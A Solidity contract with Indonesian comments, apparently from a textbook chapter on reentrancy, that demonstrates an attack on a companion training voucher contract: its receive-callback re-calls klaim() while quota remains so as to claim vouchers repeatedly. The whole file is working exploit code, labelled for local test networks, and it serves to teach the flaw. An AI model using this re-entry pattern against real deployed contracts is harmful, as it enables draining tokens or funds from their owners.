// SPDX-License-Identifier: MIT
pragma solidity ^0.8.24;

import {IVoucher, IPenerimaVoucher} from "./VoucherPelatihan.sol";

/// @title Dompet kontrak jahat untuk peragaan reentrancy (Bab 22.1)
/// @notice Saat diberi tahu menerima voucher, kontrak ini langsung memanggil klaim() lagi selama kuota masih ada.
///         Hanya untuk latihan di jaringan uji lokal.
contract PenyerangVoucher is IPenerimaVoucher {
    IVoucher public immutable sasaran;
    uint256 public kaliMasuk;

    constructor(address alamatSasaran) {
        sasaran = IVoucher(alamatSasaran);
    }

    function serang() external {
        sasaran.klaim();
    }

    function voucherDiterima(uint256) external {
        if (msg.sender != address(sasaran)) return;
        kaliMasuk += 1;
        if (sasaran.sisa() > 0) {
            try sasaran.klaim() {} catch {} // bila ditolak, cukup berhenti; voucher pertama tetap diterima
        }
    }
}
